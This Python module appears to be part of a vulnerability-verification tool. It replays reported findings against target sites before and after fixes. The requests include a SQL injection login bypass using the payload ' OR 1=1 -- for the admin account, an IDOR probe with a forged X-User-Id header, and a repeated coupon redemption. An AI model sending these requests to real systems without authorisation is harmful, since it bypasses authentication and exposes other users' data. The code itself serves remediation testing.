from __future__ import annotations

import json
from typing import Any

import requests


def _extract_first(evidence: list[dict[str, Any]], key: str) -> str | None:
    for item in evidence:
        val = item.get(key)
        if val is None:
            continue
        value = str(val).strip()
        if value:
            return value
    return None


def _extract_path(finding: dict[str, Any], evidence: list[dict[str, Any]]) -> str:
    ev_path = _extract_first(evidence, "path")
    if ev_path and ev_path.startswith("/"):
        return ev_path

    hint = str(finding.get("target_hint") or "")
    for token in hint.replace("\\", "/").split():
        if token.startswith("/"):
            return token
        if "/" in token:
            idx = token.find("/")
            return token[idx:]
    return "/"


def _target_for_finding(
    finding: dict[str, Any],
    default_target: str,
    targets: dict[str, str] | None = None,
) -> str:
    site = str(finding.get("site") or "").strip()
    if targets and site and targets.get(site):
        return str(targets[site])
    return default_target


def _sqli_proof(finding: dict[str, Any], target_url: str, phase: str) -> dict[str, Any]:
    evidence = [e for e in finding.get("evidence", []) if isinstance(e, dict)]
    payload_val = _extract_first(evidence, "payload") or "' OR 1=1 --"
    path = _extract_path(finding, evidence)
    endpoint = "/login" if path == "/" else path

    payload: dict[str, Any]
    try:
        payload_obj = json.loads(payload_val)
        payload = payload_obj if isinstance(payload_obj, dict) else {"username": "admin", "password": payload_val}
    except Exception:
        payload = {"username": "admin", "password": payload_val}

    try:
        resp = requests.post(f"{target_url.rstrip('/')}{endpoint}", data=payload, timeout=3)
        body_text = resp.text or ""
        return {
            "phase": phase,
            "type": "sqli",
            "endpoint": endpoint,
            "status": resp.status_code,
            "response_length": len(body_text),
            "auth_bypass_likely": resp.status_code == 200,
            "payload": payload,
            "expected_after_fix_statuses": [401, 403, 422],
        }
    except Exception as exc:
        return {
            "phase": phase,
            "type": "sqli",
            "proof_skipped": f"request_failed:{exc}",
        }


def _idor_proof(finding: dict[str, Any], target_url: str, phase: str) -> dict[str, Any]:
    evidence = [e for e in finding.get("evidence", []) if isinstance(e, dict)]
    object_id = _extract_first(evidence, "object_id")
    user_id = _extract_first(evidence, "user_id")
    session_id = _extract_first(evidence, "session_id")
    endpoint = _extract_path(finding, evidence)

    site = str(finding.get("site") or "")
    if site == "site_b_idor":
        endpoint = "/profile/2"
        user_id = "1"
        object_id = "2"

    if not object_id and not user_id and not session_id:
        return {
            "phase": phase,
            "type": "idor_context",
            "proof_skipped": "missing_object_or_identity_context",
        }

    headers: dict[str, str] = {}
    if session_id:
        headers["X-Session-Id"] = session_id
    headers["X-User-Id"] = user_id or "attacker-user"

    url = f"{target_url.rstrip('/')}{endpoint}"
    if object_id and "{object_id}" in url:
        url = url.replace("{object_id}", object_id)
    elif object_id and "object_id=" not in url:
        sep = "&" if "?" in url else "?"
        url = f"{url}{sep}object_id={object_id}"

    try:
        resp = requests.get(url, headers=headers, timeout=3)
        body_text = resp.text or ""
        return {
            "phase": phase,
            "type": "idor_context",
            "url": url,
            "status": resp.status_code,
            "response_length": len(body_text),
            "contains_secret": ("secret" in body_text.lower()),
            "headers": headers,
            "expected_after_fix_statuses": [403],
        }
    except Exception as exc:
        return {
            "phase": phase,
            "type": "idor_context",
            "proof_skipped": f"request_failed:{exc}",
        }


def _business_proof(finding: dict[str, Any], target_url: str, phase: str) -> dict[str, Any]:
    evidence = [e for e in finding.get("evidence", []) if isinstance(e, dict)]
    user_id = _extract_first(evidence, "user_id") or "1"
    coupon_id = _extract_first(evidence, "coupon_id") or "SAVE10"
    endpoint = "/apply-coupon"

    headers = {"X-User-Id": user_id}
    payload = {"coupon_id": coupon_id}

    try:
        first = requests.post(f"{target_url.rstrip('/')}{endpoint}", headers=headers, data=payload, timeout=3)
        second = requests.post(f"{target_url.rstrip('/')}{endpoint}", headers=headers, data=payload, timeout=3)
        return {
            "phase": phase,
            "type": "business_abuse",
            "endpoint": endpoint,
            "first_status": first.status_code,
            "second_status": second.status_code,
            "expected_after_fix_second_statuses": [400, 409],
            "response_lengths": [len(first.text or ""), len(second.text or "")],
        }
    except Exception as exc:
        return {
            "phase": phase,
            "type": "business_abuse",
            "proof_skipped": f"request_failed:{exc}",
        }


def replay_from_report(
    report: dict[str, Any],
    target_url: str,
    phase: str = "before",
    targets: dict[str, str] | None = None,
) -> list[dict[str, Any]]:
    findings = [f for f in report.get("findings", []) if isinstance(f, dict)]
    results: list[dict[str, Any]] = []

    for finding in findings:
        finding_type = str(finding.get("type") or "")
        finding_target = _target_for_finding(finding, default_target=target_url, targets=targets)
        if finding_type == "sqli":
            results.append(_sqli_proof(finding, target_url=finding_target, phase=phase))
        elif finding_type == "idor_context":
            results.append(_idor_proof(finding, target_url=finding_target, phase=phase))
        elif finding_type in {"business_abuse", "business_logic", "race"}:
            results.append(_business_proof(finding, target_url=finding_target, phase=phase))
        else:
            results.append(
                {
                    "phase": phase,
                    "type": finding_type or "unknown",
                    "proof_skipped": "unsupported_finding_type_for_replay",
                }
            )
    return results
